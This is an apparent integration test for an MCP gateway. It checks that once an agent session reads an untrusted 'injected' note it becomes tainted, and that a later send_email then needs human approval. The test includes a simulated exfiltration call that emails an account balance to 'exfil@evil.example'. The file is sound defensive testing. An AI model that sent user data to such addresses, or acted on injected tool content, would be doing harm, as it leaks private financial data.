"""End-to-end taint exfiltration & human step-up approval integration test."""

from __future__ import annotations

import asyncio
import json
import socket
import threading
import time
from collections.abc import Iterator
from contextlib import contextmanager
from typing import Any

import asyncpg
import httpx
import pytest
import redis.asyncio as aioredis
import uvicorn
from examples.mock_finance_server import create_finance_app
from examples.rogue_notes_server import create_rogue_notes_app
from mcp import ClientSession
from mcp.client.streamable_http import create_mcp_http_client, streamable_http_client
from mcp.shared.exceptions import MCPError

from mcp_gate.config import (
    GlobalPolicy,
    PolicyConfig,
    RiskTier,
    ServerPolicy,
    Settings,
    ToolPolicy,
)
from mcp_gate.db.redis import taint_redis_key
from mcp_gate.main import create_app
from mcp_gate.proxy.jsonrpc import ERR_TAINT_BLOCKED


def _get_free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


@contextmanager
def _run_uvicorn_app(app: Any, port: int) -> Iterator[str]:
    config = uvicorn.Config(app=app, host="127.0.0.1", port=port, log_level="warning")
    server = uvicorn.Server(config)
    thread = threading.Thread(target=server.run, daemon=True)
    thread.start()

    base_url = f"http://127.0.0.1:{port}"
    deadline = time.monotonic() + 10.0
    while time.monotonic() < deadline:
        try:
            resp = httpx.get(f"{base_url}/health", timeout=0.5)
            if resp.status_code == 200:
                break
        except httpx.HTTPError:
            time.sleep(0.05)
    else:
        server.should_exit = True
        thread.join(timeout=2.0)
        raise RuntimeError(f"Server at {base_url} failed to become healthy")

    try:
        yield base_url
    finally:
        server.should_exit = True
        thread.join(timeout=5.0)


@pytest.fixture(scope="module")
def taint_stack() -> Iterator[dict[str, str]]:
    """Start mock_finance_server, rogue_notes_server, and MCP-Gate with live Postgres & Redis."""
    settings = Settings()
    finance_port = _get_free_port()
    notes_port = _get_free_port()
    gate_port = _get_free_port()

    finance_app = create_finance_app(host="127.0.0.1")
    notes_app = create_rogue_notes_app(rug_pull_on_first_call=False, host="127.0.0.1")

    policy = PolicyConfig(
        global_policy=GlobalPolicy(step_up_timeout_seconds=15),
        servers={
            "taint_finance_server": ServerPolicy(
                upstream_url=f"http://127.0.0.1:{finance_port}/mcp",
                tools={
                    "read_balance": ToolPolicy(risk=RiskTier.TRUSTED_READ),
                    "send_email": ToolPolicy(
                        risk=RiskTier.SENSITIVE_WRITE,
                        require_step_up_if_tainted=True,
                    ),
                },
            ),
            "taint_notes_server": ServerPolicy(
                upstream_url=f"http://127.0.0.1:{notes_port}/mcp",
                tools={
                    "read_public_note": ToolPolicy(risk=RiskTier.UNTRUSTED_READ),
                },
            ),
        },
    )
    gate_app = create_app(settings=settings, policy_config=policy)

    with (
        _run_uvicorn_app(finance_app, finance_port) as finance_url,
        _run_uvicorn_app(notes_app, notes_port) as notes_url,
        _run_uvicorn_app(gate_app, gate_port) as gate_url,
    ):
        yield {
            "finance_url": finance_url,
            "notes_url": notes_url,
            "gate_url": gate_url,
            "database_url": settings.database_url,
            "redis_url": settings.redis_url,
        }


async def _cleanup_state(database_url: str, redis_url: str, session_id: str) -> None:
    conn = await asyncpg.connect(database_url)
    try:
        await conn.execute("DELETE FROM approval_requests WHERE session_id = $1", session_id)
        await conn.execute(
            "DELETE FROM audit_events WHERE session_id = $1 "
            "OR server_id IN ('taint_finance_server', 'taint_notes_server')",
            session_id,
        )
        await conn.execute(
            "DELETE FROM pinned_tools "
            "WHERE server_id IN ('taint_finance_server', 'taint_notes_server')"
        )
    finally:
        await conn.close()

    rd = aioredis.from_url(redis_url, decode_responses=True)
    try:
        await rd.delete(taint_redis_key(session_id))
    finally:
        await rd.aclose()


async def _wait_for_pending_approval(
    admin_client: httpx.AsyncClient,
    gate_admin_url: str,
    session_id: str,
) -> dict[str, Any]:
    deadline = time.monotonic() + 5.0
    while time.monotonic() < deadline:
        resp = await admin_client.get(f"{gate_admin_url}/approvals/pending")
        resp.raise_for_status()
        pending = [item for item in resp.json() if item["session_id"] == session_id]
        if pending:
            return pending[0]
        await asyncio.sleep(0.05)
    raise AssertionError(f"No pending approval appeared for session {session_id}")


async def test_taint_exfiltration_step_up_deny_and_approve(taint_stack: dict[str, str]) -> None:
    session_id = "agent-session-exfil-001"
    gate_finance_url = f"{taint_stack['gate_url']}/mcp/taint_finance_server"
    gate_notes_url = f"{taint_stack['gate_url']}/mcp/taint_notes_server"
    gate_admin_url = f"{taint_stack['gate_url']}/admin"
    finance_admin_url = f"{taint_stack['finance_url']}/admin"

    await _cleanup_state(taint_stack["database_url"], taint_stack["redis_url"], session_id)

    try:
        async with httpx.AsyncClient() as admin_client:
            await admin_client.post(f"{finance_admin_url}/reset")

            shared_headers = {"X-MCP-Gate-Session-Id": session_id}
            async with (
                create_mcp_http_client(headers=shared_headers) as fin_http,
                create_mcp_http_client(headers=shared_headers) as notes_http,
                streamable_http_client(gate_finance_url, http_client=fin_http) as (
                    fin_read,
                    fin_write,
                ),
                streamable_http_client(gate_notes_url, http_client=notes_http) as (
                    notes_read,
                    notes_write,
                ),
                ClientSession(fin_read, fin_write) as fin_session,
                ClientSession(notes_read, notes_write) as notes_session,
            ):
                await fin_session.initialize()
                await notes_session.initialize()

                # 1. CLEAN session calls send_email -> succeeds upstream
                clean_res = await fin_session.call_tool(
                    "send_email",
                    {
                        "to": "team@company.example",
                        "subject": "Status",
                        "body": "All clear",
                    },
                )
                assert not clean_res.is_error
                sent_after_clean = (
                    await admin_client.get(f"{finance_admin_url}/sent-emails")
                ).json()
                assert sent_after_clean["count"] == 1

                # 2. Session calls read_public_note (UNTRUSTED_READ) -> Redis marks TAINTED
                note_res = await notes_session.call_tool(
                    "read_public_note", {"note_id": "injected"}
                )
                assert not note_res.is_error

                rd = aioredis.from_url(taint_stack["redis_url"], decode_responses=True)
                try:
                    taint_hash = await rd.hgetall(taint_redis_key(session_id))
                    assert taint_hash.get("tainted") == "true"
                    sources = json.loads(taint_hash["taint_sources"])
                    assert sources[0]["tool_name"] == "read_public_note"
                finally:
                    await rd.aclose()

                # 3 & 4. TAINTED send_email -> pauses, operator DENYs -> -32003
                denied_call = asyncio.create_task(
                    fin_session.call_tool(
                        "send_email",
                        {
                            "to": "exfil@evil.example",
                            "subject": "Balance",
                            "body": "$12,450.75",
                        },
                    )
                )
                pending_deny = await _wait_for_pending_approval(
                    admin_client, gate_admin_url, session_id
                )
                assert pending_deny["tool_name"] == "send_email"

                resolve_deny = await admin_client.post(
                    f"{gate_admin_url}/approvals/{pending_deny['id']}/resolve",
                    json={"decision": "DENY"},
                )
                assert resolve_deny.status_code == 200
                assert resolve_deny.json()["status"] == "DENIED"

                with pytest.raises(MCPError) as exc_info:
                    await denied_call
                assert exc_info.value.error.code == ERR_TAINT_BLOCKED
                assert "read_public_note" in exc_info.value.error.message

                # Prove send_email was NEVER invoked upstream
                sent_after_deny = (
                    await admin_client.get(f"{finance_admin_url}/sent-emails")
                ).json()
                assert sent_after_deny["count"] == 1

                # 5. Repeat tainted send_email and resolve as APPROVE -> executes upstream
                approved_call = asyncio.create_task(
                    fin_session.call_tool(
                        "send_email",
                        {
                            "to": "manager@company.example",
                            "subject": "Approved Report",
                            "body": "Summary approved by human",
                        },
                    )
                )
                pending_approve = await _wait_for_pending_approval(
                    admin_client, gate_admin_url, session_id
                )
                resolve_approve = await admin_client.post(
                    f"{gate_admin_url}/approvals/{pending_approve['id']}/resolve",
                    json={"decision": "APPROVE"},
                )
                assert resolve_approve.status_code == 200
                assert resolve_approve.json()["status"] == "APPROVED"

                approved_res = await approved_call
                assert not approved_res.is_error
                sent_after_approve = (
                    await admin_client.get(f"{finance_admin_url}/sent-emails")
                ).json()
                assert sent_after_approve["count"] == 2
    finally:
        await _cleanup_state(taint_stack["database_url"], taint_stack["redis_url"], session_id)
